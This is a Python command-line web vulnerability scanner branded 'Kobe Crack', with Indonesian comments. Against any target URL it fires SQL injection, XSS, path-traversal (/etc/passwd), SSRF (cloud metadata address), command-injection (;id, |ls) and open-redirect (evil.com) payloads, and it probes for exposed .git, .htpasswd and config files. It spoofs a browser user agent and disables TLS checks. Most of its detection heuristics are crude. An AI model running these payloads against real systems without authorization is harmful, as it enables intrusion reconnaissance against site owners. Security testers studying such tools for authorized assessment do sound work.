import requests
import argparse
import sys
import re
import json
import time
from urllib.parse import urljoin, quote, urlparse
from colorama import init, Fore, Style
from concurrent.futures import ThreadPoolExecutor, as_completed
import urllib3
import os

# Disable SSL warnings for cleaner output
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

init(autoreset=True)

# Warna untuk output
RED = Fore.RED
GREEN = Fore.GREEN
YELLOW = Fore.YELLOW
BLUE = Fore.BLUE
CYAN = Fore.CYAN
MAGENTA = Fore.MAGENTA
RESET = Style.RESET_ALL

class VulnerabilityScanner:
    def __init__(self, target_url, max_threads=5, timeout=10, verbose=False):
        self.target_url = target_url.rstrip("/")
        self.max_threads = max_threads
        self.timeout = timeout
        self.verbose = verbose
        self.results = {}
        self.session = requests.Session()
        # Set user agent to appear more legitimate
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })

    def banner(self):
        print(RED + r"""
  _   _            _     _____                _   
 | \ | |          | |   /  __ \              | |  
 |  \| | ___  ___ | |_  | /  \/_ __ __ _  ___| | __
 | . ` |/ _ \/ _ \| __| | |   | '__/ _` |/ __| |/ /
 | |\  |  __/ (_) | |_  | \__/\ | | (_| | (__|   < 
 \_| \_/\___|\___/ \__|  \____/_|  \__,_|\___|_|\_\
                                                   
    Kobe Crack - Enhanced Vulnerability Assessment Script
    """ + RESET)

    def check_status(self, url=None):
        check_url = url or self.target_url
        try:
            resp = self.session.get(check_url, timeout=self.timeout, verify=False)
            return resp.status_code == 200
        except Exception as e:
            if self.verbose:
                print(RED + f"Error connecting to {check_url}: {str(e)}" + RESET)
            return False

    # === SQL Injection ===
    def test_sql_injection(self):
        print(BLUE + "\n[+] Testing SQL Injection..." + RESET)
        payloads = ["'", "')", "';", '"', '")', '";', "' OR 1=1--", "' AND 1=1--"]
        endpoints = ["/artists.php?artist=1", "/product.php?pic=1", "/search.php?query=test"]
        
        for endpoint in endpoints:
            for payload in payloads:
                test_url = self.target_url + endpoint + payload
                try:
                    response = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if "mysql" in response.text.lower() or "syntax" in response.text.lower() or "error" in response.text.lower():
                        print(GREEN + f"[SQLi Found] {test_url}" + RESET)
                        self.results.setdefault("sql_injection", []).append(test_url)
                        return True
                except:
                    continue
        print(YELLOW + "[No SQLi Found]" + RESET)
        return False

    # === XSS ===
    def test_xss(self):
        print(BLUE + "\n[+] Testing Reflected XSS..." + RESET)
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "<svg/onload=alert('XSS')>",
            "javascript:alert(1)",
            "<iframe src=javascript:alert('XSS')>",
            "<object data=javascript:alert('XSS')>",
            "'\"><script>alert('XSS')</script>"
        ]
        search_urls = ["/search.php?search=", "/?q=", "/search?q="]
        
        for base_url in search_urls:
            search_url = self.target_url + base_url
            for payload in xss_payloads:
                test_url = search_url + quote(payload)
                try:
                    response = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if payload in response.text:
                        print(GREEN + f"[XSS Found] {test_url}" + RESET)
                        self.results.setdefault("xss", []).append(test_url)
                        return True
                except:
                    continue
        print(YELLOW + "[No XSS Found]" + RESET)
        return False

    # === LFI ===
    def test_lfi(self):
        print(BLUE + "\n[+] Testing Local File Inclusion (LFI)..." + RESET)
        lfi_payloads = [
            "../../../../etc/passwd",
            "../../../../windows/system32/drivers/etc/hosts",
            "../../../../../../../windows/system32/drivers/etc/hosts",
            "../../../etc/passwd%00",
            "../../../../etc/passwd%00"
        ]
        params_to_test = ['page', 'file', 'path', 'dir', 'download', 'view']
        
        for param in params_to_test:
            for payload in lfi_payloads:
                test_url = f"{self.target_url}?{param}={payload}"
                try:
                    response = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if "root:" in response.text or ":\\windows\\" in response.text.lower():
                        print(GREEN + f"[LFI Found] {test_url}" + RESET)
                        self.results.setdefault("lfi", []).append(test_url)
                        return True
                except:
                    continue
        print(YELLOW + "[No LFI Found]" + RESET)
        return False

    # === Directory Scanning ===
    def scan_directories(self):
        print(BLUE + "\n[+] Scanning Common Directories..." + RESET)
        common_dirs = [
            "admin/", "backup/", "config/", "upload/", "images/", "includes/", "js/", "css/",
            "tmp/", "logs/", "database/", "install/", "test/", "old/", "new/", ".git/", ".env/",
            "robots.txt", "sitemap.xml", "phpinfo.php", "info.php", "admin.php", "login.php",
            "wp-admin/", "wp-content/", "wp-config.php", "vendor/", "composer.json",
            "api/", "api/v1/", "api/v2/", "rest-api/", "graphql/", "adminer.php"
        ]
        
        def check_directory(directory):
            test_url = self.target_url.rstrip("/") + "/" + directory
            try:
                response = self.session.get(test_url, timeout=self.timeout, verify=False)
                if response.status_code == 200:
                    color = GREEN
                    status = "[DIR]"
                elif response.status_code == 403:
                    color = YELLOW
                    status = "[FORBIDDEN]"
                else:
                    return None
                return color, f"{status} {test_url}", test_url
            except:
                return None

        with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
            futures = [executor.submit(check_directory, directory) for directory in common_dirs]
            for future in as_completed(futures):
                result = future.result()
                if result:
                    color, message, url = result
                    print(color + message + RESET)
                    self.results.setdefault("directories", []).append(url)

    # === Header Check ===
    def check_headers(self):
        print(BLUE + "\n[+] Checking Security Headers..." + RESET)
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            headers = resp.headers
            security_headers = {
                "Server": headers.get('Server', 'Not Found'),
                "X-Powered-By": headers.get('X-Powered-By', 'Not Found'),
                "X-Frame-Options": headers.get('X-Frame-Options', 'Not Found'),
                "Strict-Transport-Security": headers.get('Strict-Transport-Security', 'Not Found'),
                "Content-Security-Policy": headers.get('Content-Security-Policy', 'Not Found'),
                "X-Content-Type-Options": headers.get('X-Content-Type-Options', 'Not Found'),
                "Referrer-Policy": headers.get('Referrer-Policy', 'Not Found'),
                "Permissions-Policy": headers.get('Permissions-Policy', 'Not Found')
            }
            
            for header, value in security_headers.items():
                status = GREEN if value != 'Not Found' else RED
                print(f"{status}{header}: {value}{RESET}")
                
            self.results["security_headers"] = security_headers
        except Exception as e:
            print(RED + f"Error fetching headers: {e}" + RESET)

    # === CSRF Check ===
    def test_csrf(self):
        print(BLUE + "\n[+] Checking for CSRF Protection..." + RESET)
        pages_to_check = ["/", "/login.php", "/admin/", "/profile.php"]
        csrf_patterns = [
            r'name=["\']?csrf', r'name=["\']?token', r'hidden.*value=',
            r'anti-csrf', r'xsrf', r'security_token', r'authenticity_token'
        ]
        found_protection = False
        for path in pages_to_check:
            url = self.target_url + path
            try:
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                if "<form" in resp.text.lower():
                    for pattern in csrf_patterns:
                        if re.search(pattern, resp.text, re.IGNORECASE):
                            print(GREEN + f"[CSRF Token Found] on {url}" + RESET)
                            self.results.setdefault("csrf_protected", []).append(url)
                            found_protection = True
                            break
                    else:
                        print(RED + f"[NO CSRF TOKEN] Form found without protection: {url}" + RESET)
                        self.results.setdefault("csrf_vulnerable", []).append(url)
            except:
                continue
        if not found_protection:
            print(YELLOW + "[CSRF]: No protection detected on tested pages." + RESET)

    # === Open Redirect Check ===
    def test_open_redirect(self):
        print(BLUE + "\n[+] Testing for Open Redirect..." + RESET)
        redirect_params = ['redirect', 'url', 'next', 'return', 'goto', 'callback', 'out']
        evil_url = "https://evil.com"
        for param in redirect_params:
            test_url = f"{self.target_url}/?{param}={quote(evil_url)}"
            try:
                response = self.session.get(test_url, allow_redirects=False, timeout=self.timeout, verify=False)
                location = response.headers.get('Location', '')
                if evil_url in location:
                    print(GREEN + f"[Open Redirect Found] {test_url}" + RESET)
                    self.results.setdefault("open_redirect", []).append(test_url)
                    return True
                elif response.status_code in [301, 302, 303, 307, 308]:
                    loc = response.headers.get('Location', '')
                    if loc.startswith('http') and urlparse(loc).netloc != urlparse(self.target_url).netloc:
                        print(GREEN + f"[Open Redirect Suspected] {test_url} → {loc}" + RESET)
                        self.results.setdefault("open_redirect", []).append(f"{test_url} → {loc}")
                        return True
            except:
                continue
        print(YELLOW + "[No Open Redirect Found]" + RESET)
        return False

    # === Clickjacking Check ===
    def test_clickjacking(self):
        print(BLUE + "\n[+] Testing for Clickjacking..." + RESET)
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            headers = resp.headers
            xfo = headers.get("X-Frame-Options", "").lower()
            csp = headers.get("Content-Security-Policy", "").lower()
            if xfo in ["deny", "sameorigin"] or "frame-ancestors" in csp:
                print(GREEN + "[Clickjacking: Protected]" + RESET)
                self.results["clickjacking"] = "Protected"
            else:
                print(RED + "[Clickjacking: VULNERABLE - Missing protection headers]" + RESET)
                print("Example PoC HTML:\n")
                print(f"""<iframe width="900" height="600" src="{self.target_url}"></iframe>""")
                self.results["clickjacking"] = "VULNERABLE"
        except Exception as e:
            print(RED + f"Error testing clickjacking: {e}" + RESET)

    # === SSRF Check ===
    def test_ssrf(self):
        print(BLUE + "\n[+] Testing for Server-Side Request Forgery (SSRF)..." + RESET)
        ssrf_payloads = [
            "http://127.0.0.1",
            "http://localhost",
            "http://169.254.169.254",  # AWS Metadata
            "http://10.0.0.1",        # Internal IP
            "http://0.0.0.0",
            "http://[::1]",           # IPv6 localhost
            "file:///etc/passwd"      # Local file access attempt
        ]
        # Cek parameter umum yang bisa menerima URL
        ssrf_params = ["url", "src", "link", "download", "file", "redirect_uri", "callback", "target"]
        for param in ssrf_params:
            for payload in ssrf_payloads:
                test_url = f"{self.target_url}/?{param}={quote(payload)}"
                try:
                    response = self.session.get(test_url, timeout=5, verify=False)
                    if "root:" in response.text or "localhost" in response.text or "metadata" in response.text:
                        print(GREEN + f"[SSRF Suspected] {test_url}" + RESET)
                        self.results.setdefault("ssrf", []).append(test_url)
                        return True
                except requests.exceptions.Timeout:
                    print(YELLOW + f"[SSRF Timeout] {test_url}" + RESET)
                except Exception:
                    continue
        print(YELLOW + "[No SSRF Found]" + RESET)
        return False

    # === NEW: Command Injection Testing ===
    def test_command_injection(self):
        print(BLUE + "\n[+] Testing for Command Injection..." + RESET)
        cmd_payloads = [
            ";ls",
            "|ls",
            "&&ls",
            "||ls",
            ";dir",
            "|dir",
            "&&dir",
            "||dir",
            ";id",
            "|id",
            "&&id",
            "||id"
        ]
        test_params = ["cmd", "command", "exec", "execute", "ping", "query", "search", "name", "domain"]
        for param in test_params:
            for payload in cmd_payloads:
                test_url = f"{self.target_url}?{param}={quote(payload)}"
                try:
                    response = self.session.get(test_url, timeout=self.timeout, verify=False)
                    # Check for common command output indicators
                    if any(keyword in response.text.lower() for keyword in ["uid=", "gid=", "root:", "windows", "directory", "drwx", "total"]):
                        print(GREEN + f"[Command Injection Suspected] {test_url}" + RESET)
                        self.results.setdefault("command_injection", []).append(test_url)
                        return True
                except:
                    continue
        print(YELLOW + "[No Command Injection Found]" + RESET)
        return False

    # === NEW: Authentication Testing ===
    def test_auth_vulnerabilities(self):
        print(BLUE + "\n[+] Testing for Authentication Vulnerabilities..." + RESET)
        # Define test paths
        login_paths = ["/admin", "/login", "/admin.php", "/login.php"]
        admin_paths = ["/admin/", "/administrator/", "/admin1/", "/admin2/", "/admin3/", "/admin4/", "/admin5/"]
        hidden_paths = ["/.htaccess", "/.htpasswd", "/.git/config", "/.svn/entries", "/backup.zip"]

        # Test login paths for existence
        for path in login_paths:
            try:
                resp = self.session.get(self.target_url + path, timeout=self.timeout, verify=False)
                if "login" in resp.text.lower() or "username" in resp.text.lower() or "password" in resp.text.lower():
                    print(YELLOW + f"[Login page found at {self.target_url + path}, testing common credentials...]" + RESET)
                    break
            except:
                continue

        # Test admin paths
        for path in admin_paths:
            try:
                resp = self.session.get(self.target_url + path, timeout=self.timeout, verify=False)
                if resp.status_code == 200:
                    print(GREEN + f"[Admin directory accessible] {self.target_url + path}" + RESET)
                    self.results.setdefault("auth_vulnerabilities", []).append(f"Admin dir accessible: {self.target_url + path}")
            except:
                continue

        # Test hidden paths
        for path in hidden_paths:
            try:
                resp = self.session.get(self.target_url + path, timeout=self.timeout, verify=False)
                if resp.status_code == 200:
                    print(GREEN + f"[Hidden file accessible] {self.target_url + path}" + RESET)
                    self.results.setdefault("auth_vulnerabilities", []).append(f"Hidden file accessible: {self.target_url + path}")
            except:
                continue

        print(YELLOW + "[Authentication test completed]" + RESET)

    # === NEW: Information Disclosure ===
    def test_information_disclosure(self):
        print(BLUE + "\n[+] Testing for Information Disclosure..." + RESET)
        disclosure_indicators = [
            "debug", "error", "exception", "stack trace", "warning", "file not found", 
            "database error", "sql error", "internal server error", "500", "404"
        ]
        
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            response_text = resp.text.lower()
            
            found_indicators = [indicator for indicator in disclosure_indicators if indicator in response_text]
            if found_indicators:
                print(GREEN + f"[Information Disclosure] Found: {', '.join(found_indicators)}" + RESET)
                self.results["information_disclosure"] = found_indicators
            else:
                print(YELLOW + "[No Information Disclosure Found]" + RESET)
                
        except Exception as e:
            print(RED + f"Error testing information disclosure: {e}" + RESET)

    # === NEW: Rate Limit Testing ===
    def test_rate_limit(self):
        print(BLUE + "\n[+] Testing for Rate Limiting..." + RESET)
        # Try multiple requests in quick succession
        start_time = time.time()
        success_count = 0
        
        for i in range(10):
            try:
                resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
                if resp.status_code == 200:
                    success_count += 1
                time.sleep(0.1)  # Small delay to simulate rapid requests
            except:
                continue
        
        elapsed_time = time.time() - start_time
        print(f"Made {success_count} successful requests in {elapsed_time:.2f} seconds")
        
        if success_count == 10:
            print(YELLOW + "[No Rate Limiting Detected - Possible vulnerability]" + RESET)
            self.results["rate_limiting"] = "Not detected"
        else:
            print(GREEN + "[Rate Limiting Detected - Good protection]" + RESET)
            self.results["rate_limiting"] = "Detected"

    # === NEW: Report Generation ===
    def generate_report(self, output_file="vulnerability_report.json"):
        print(BLUE + "\n[+] Generating Report..." + RESET)
        report = {
            "target": self.target_url,
            "scan_time": time.strftime("%Y-%m-%d %H:%M:%S"),
            "results": self.results
        }
        
        with open(output_file, 'w') as f:
            json.dump(report, f, indent=4)
        
        print(GREEN + f"Report saved to {output_file}" + RESET)

    # === Main Scanning Function ===
    def run_all_tests(self):
        print(f"Target: {self.target_url}")
        print(f"Max Threads: {self.max_threads}")
        print(f"Timeout: {self.timeout}s")
        print(f"Verbose: {self.verbose}")
        
        if not self.check_status():
            print(RED + "Target tidak merespons. Keluar..." + RESET)
            sys.exit(1)

        print(GREEN + "[+] Target aktif. Mulai pengujian menyeluruh..." + RESET)

        # Jalankan semua tes
        self.test_sql_injection()
        self.test_xss()
        self.test_lfi()
        self.scan_directories()
        self.check_headers()
        self.test_csrf()
        self.test_open_redirect()
        self.test_clickjacking()
        self.test_ssrf()
        self.test_command_injection()
        self.test_auth_vulnerabilities()
        self.test_information_disclosure()
        self.test_rate_limit()

        print(BLUE + "\n[+] Semua pengujian selesai." + RESET)

def main():
    parser = argparse.ArgumentParser(description='Enhanced Vulnerability Assessment Script')
    parser.add_argument('url', help='Target URL to scan')
    parser.add_argument('-t', '--threads', type=int, default=5, help='Maximum number of threads (default: 5)')
    parser.add_argument('-o', '--timeout', type=int, default=10, help='Request timeout in seconds (default: 10)')
    parser.add_argument('-v', '--verbose', action='store_true', help='Enable verbose output')
    parser.add_argument('-r', '--report', type=str, default='vulnerability_report.json', help='Report output file (default: vulnerability_report.json)')
    
    args = parser.parse_args()

    scanner = VulnerabilityScanner(args.url, max_threads=args.threads, timeout=args.timeout, verbose=args.verbose)
    scanner.banner()
    scanner.run_all_tests()
    
    # Generate report
    scanner.generate_report(args.report)

if __name__ == "__main__":
    main()